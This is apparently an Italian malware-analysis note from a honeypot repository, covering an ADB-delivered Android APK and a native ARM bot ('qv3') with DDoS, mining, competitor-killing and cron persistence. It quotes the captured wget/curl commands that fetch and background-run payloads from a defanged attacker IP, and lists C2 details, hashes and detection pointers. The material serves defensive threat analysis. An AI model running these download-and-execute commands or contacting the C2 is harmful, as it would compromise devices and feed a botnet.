# 26 — ADB → `juan.apk` e bot `qv3` (DDoS, miner, killer)

Catturato il 2026-12-11 dall'origine `64.89.163[.]224`. I binari non sono nel repository.

## Comandi ricevuti
`wget/curl hxxp://64.89.163[.]224/juan.apk`, poi `/armv7l` (salvato come `b`) e `/armv5l` (`b5`), eseguiti in background.

## APK `com.chingusapk.juan`
- Permessi: accessibilità, amministratore dispositivo, lettura notifiche, overlay, installazione/rimozione pacchetti, scrittura impostazioni sicure, avvio al boot.
- `KyorijService` avvia come processo il binario `libbot.so` (quattro architetture) e ne registra l'output; più receiver e servizi lo riavviano.
- Sorgente Java ricostruito con jadx.

## Bot nativo (ARM, simboli presenti)
- C2 di default `64.89.163[.]224:38491`, sostituibile con le variabili `QV3_HOST` e `QV3_PORT`; protocollo proprio "qv3" con cifratura TEA (`qv3_handshake`, `qv3_read`, `qv3_write`).
- DDoS (`qv3_flood_parse`, `qv3_attack_exec`), eliminazione di altri miner (`monero_kill`, `qv3_killer_*`), `qv3_locker_*`, auto-replica `qv3_selfrep_run`, miner in `/tmp/.xmrig`.
- Persistenza `qv3_persist_install`: `/etc/cron.d/qv3b` e riscarico in `/tmp/.qv3u`.
- Limiti: il protocollo e l'auto-replica non sono stati ricostruiti in dettaglio; il C2 non è stato contattato.

## Possibile legame
L'indirizzo è nella stessa `/24` di tre delle pagine di riscatto PostgreSQL della cartella 22 (`64.89.163[.]x`). Non è una prova che sia lo stesso operatore.

## Campioni
| File | Byte | SHA-256 |
|---|---:|---|
| `adb_juan.apk` | 1951913 | `4c431fa7f4ed75f43697a33a4c99c8839678a06d9245a820ccb4b0e22a0953eb` |
| `adb_armv5l` | 916640 | `535e55b503d45b5d75f87d33dcaafb5326b6286a4d97ff4d70d4cc83bd7ee4b2` |
| `adb_armv7l` | 703684 | `eb66c52b94ef368a673a04cd22ef2eca202223e9772a0370439f329c126cdd75` |

## Rilevamento
Regole YARA in `yara/juan_qv3_bot.yar`; IOC in `ioc_feeds/`.
